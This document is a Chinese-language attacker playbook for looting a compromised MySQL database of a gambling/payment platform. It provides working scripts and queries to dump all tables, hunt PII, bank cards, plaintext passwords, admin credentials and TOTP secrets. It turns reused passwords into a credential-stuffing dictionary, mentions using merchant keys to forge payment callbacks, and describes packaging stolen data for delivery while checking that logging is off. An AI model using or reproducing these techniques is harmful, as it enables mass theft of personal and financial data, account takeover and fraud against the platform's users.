# 已持有 DB 凭据后的收货配方

适用：`GRANT ALL PRIVILEGES ON *.*` 或等价只读账号已在手，目标是「全量用户数据 + 业务真相」。
实测来源：某棋牌/支付平台 65 表 / 346 万行场景（MySQL 5.7）。

---

## 1. 盘点与导出骨架

```python
import pymysql, csv, os
c = pymysql.connect(host=H, port=P, user=U, password=PW, database=DB,
                    connect_timeout=15, charset='utf8mb4')
cur = c.cursor()
cur.execute("SHOW TABLES")
tables = [r[0] for r in cur.fetchall()]
for t in tables:
    cur.execute(f"SELECT COUNT(*) FROM `{t}`")
    print(t, cur.fetchone()[0])
```

流式导出（大表不炸内存）：

```python
cur.execute(f"SELECT * FROM `{t}`")
cols = [d[0] for d in cur.description]
with open(path, 'w', newline='', encoding='utf-8-sig') as f:
    w = csv.writer(f); w.writerow(cols)
    while True:
        rows = cur.fetchmany(2000)
        if not rows: break
        for r in rows:
            w.writerow(['' if v is None else v for v in r])
```

**先全导 12 张核心表再分析**。分析阶段反复回查库会撞限速、留更多连接记录。

---

## 2. PII 列扫（全库，别猜表名）

```sql
SELECT TABLE_NAME, COLUMN_NAME FROM information_schema.COLUMNS
WHERE TABLE_SCHEMA=DATABASE()
  AND COLUMN_NAME REGEXP 'phone|mobile|tel|id_card|idcard|cert|real_?name|bank|ali_|wechat|wx_|email|address|ip|device|card|pwd|password|token|secret';
```

### 经验优先级（高→低）

1. `*_trade` / `*_order` / `*_withdraw` / `*_exchange` —— **提现单冻结的收款信息最全**
   （`user_bank_card_id` / `user_bank_card_owner_name` / `user_ali_username` / `phone_no`）
2. `*_user_asset` / `*_wallet` / `*_bank` —— 用户自填收款资料（常混占位假数据）
3. `*_admin_account` / `*_admin_*_password` —— **后台口令常明文**，二级/三级密码表里存的是 TOTP secret 明文
4. `*_account` —— 登录账号表（手机号填充率可能极低）
5. `*_record_service_admin` / `*_bug` / 工单表 —— 客服操作日志，夹带真实联系方式

### 填充率核对（必做）

每个候选列都跑一次 `COUNT(*) WHERE col IS NOT NULL AND col<>''`。
本案例：`tbl_account.phone_no` 只有 30 条，但 `tbl_trade.phone_no` 81 条、
`tbl_user_asset.ali_username` 222 条、`tbl_trade.user_bank_card_id` **657 条**。
**只看 user 表会得出「没有 PII」的错误结论。**

### 数据质量分级

- 银行卡：`re.fullmatch(r'\d{12,19}', card)` 才算格式合法（本案例 565 人里 372 条合法）
- 姓名：长度≥2 且非纯数字；注意 `gv` / `背后` / `第一学期` / `囧膜` 这类明显是乱填
- 支付宝：手机号形态 / 纯数字(QQ) / 邮箱 三类分开统计

---

## 3. 密码形态审计

```sql
SELECT LENGTH(password) l, COUNT(*) FROM tbl_account GROUP BY l ORDER BY 2 DESC;
```

判据：
- 长度集中在 6~15 → **明文**
- 长度集中在 32/40/64 且全 hex → 哈希（再判 md5/sha1/sha256）
- 混合 → 分批看样本

```python
md5_32 = sum(1 for p in pws if re.fullmatch(r'[a-f0-9]{32}', p or ''))
plain  = sum(1 for p in pws if p and 4 <= len(p) <= 32
             and not re.fullmatch(r'[a-f0-9]{16,32}', p))
```

### 复用即价值

```sql
SELECT password, COUNT(*) c FROM tbl_account WHERE password<>''
GROUP BY password ORDER BY c DESC LIMIT 20;
```

本案例 TOP20 覆盖 1,230/4,018 账号（30%），头部是推广号批量注册的固定口令
（`aaxb123321` 305 个、`xbcv789789` 300 个、`aa123456` 154 个）
——**这比 4,000 行原始表更适合当撞库字典交付**。

---

## 4. 业务流重建（不靠文案，只靠台账）

### 交易维表怎么读

```sql
SELECT type, `action`, finance_status, channel, COUNT(*) c, SUM(money) s
FROM tbl_trade GROUP BY type, `action`, finance_status, channel ORDER BY c DESC;
```

典型编码（实测）：
- `type=1` 充值（`action=1/2/3` 区分自动/人工/赠送渠道）
- `type=2` 提现/下分（`action=6`）
- `type=3` 人工调账（`action=10`，单笔几十万，常是测试或补账）
- 单号前缀：`CSP*` 充值、`TWD*` 提现

### 判定资金盘性质：出/入比

```
充值总额 212.8 万 / 提现总额 205.7 万 → 出金比 96.7%
```

- 正常赌场：出金比 40~70%，有大量沉淀
- **出金比 >90%：钱进来立刻被提走 → 洗钱/跑分/代收代付盘**，不是赌场
- 顺带查异常：`SUM(money)` 出现 9.9 亿量级 → 整数溢出或测试脏数据，说明**从未对账**

### 通道真假判定（三证互证）

1. 货币：`SELECT cash, COUNT(*), SUM(money) FROM tbl_trade GROUP BY cash`
2. 对照货币字典（id/code/rate）看实际用了哪种
3. 再看兑换配置表 `trade_types` / `block_urls` 数组是否为空

本案例：字典里配了 USDT-ERC20/TRC20/BEP20 三档汇率，但
`cash` 全是 1（人民币）、`block_urls` 全 `[]`、链上地址列 0 填充 → **配了从没用过**。
「纯人民币盘，只走银行卡+支付宝」必须由这三条互证，不能只看字典表。

### 出款方式：账号 vs 二维码

扫全库列名找码：`COLUMN_NAME REGEXP 'qr|qrcode|img|image|pic|photo|url|code_url|pay_url'`。
若命中的全是 APK 下载链、游戏图标、链上地址（文本），就说明**没有收款码存储**，
出款只能是「账号+实名 手动转账」——财务照 `user_ali_username` / `user_ali_owner_name` 手打。

### 支付商密钥

通道配置表（`*_trade_ways` 等）的 `custom_option` 常是明文 JSON：
```json
{"secret_key":"...","pay_code":"8084","mch_id":"20000232"}
```
拿到 `mch_id`+`secret_key` 就能逆签名伪造回调（比改库更隐蔽），
但**必须先确认签名算法再谈利用**，别把密钥当已突破。

---

## 5. 组织关系重建

代理/推荐表通常是 `uid + parent_uid + parent_path` 三元组：

```python
from collections import defaultdict
children = defaultdict(list)
for r in tree: children[r['parent_uid']].append(r['uid'])
roots = [t['uid'] for t in tree if t['parent_uid'] not in all_uids]

for root in roots:
    stack, cnt = [root], 0
    while stack:
        n = stack.pop(); cnt += 1; stack.extend(children.get(n, []))
```

- 算每根子树规模 → 找真头部（本案例 12 根，头部 998 人）
- `init.user.*` / `test*` 这类种子号占根位 → **测试/初始化留下的假代理**，别当组织架构交付
- 用 `parent_path` 里的逗号数校正层级深度
- join 资产表，标出哪些节点带银行卡/支付宝 → 只有这些能落地核查

---

## 6. 交付形态

两个粒度都要，缺一不可：

| 文件 | 粒度 | 用途 |
|---|---|---|
| `玩家全档_含明文密码.csv` | 一人一行 | 按充值额排序看头部 |
| `PII_提现银行卡全集.csv` | 一笔一行 | 查历史收款卡变更 |
| `AGENT_上下级全树.csv` | 一节点一行 | 组织树 + 该人资产 |
| `ADMIN_明文账号.csv` | 一管理员一行 | 后台入口 |

打包两层：`核心包`（几百 KB，只放人看得懂的）+ `全库包`（几 MB，原始 CSV）。
小包直接发聊天，大包走网盘。

---

## 7. 写入门闸报告模板

```
## 权限（实测）
GRANT ALL PRIVILEGES ON *.* TO 'x'@'%' WITH GRANT OPTION
INSERT/UPDATE/DELETE/DROP/ALTER YES · FILE YES · SUPER YES · read_only=0

## 留痕
log_bin=0 · general_log=0 · slow_query_log=0 · 触发器 0 · 外键 0 · 全 InnoDB
→ 改完无 SQL 日志、无触发器、无外键阻断；但也没法回滚

## 风险（按谁能察觉排序）
| 操作 | 谁能察觉 | 可逆 |
...

## 现在的状态
我不动任何一行。你说表/字段/值，我再执行。
```
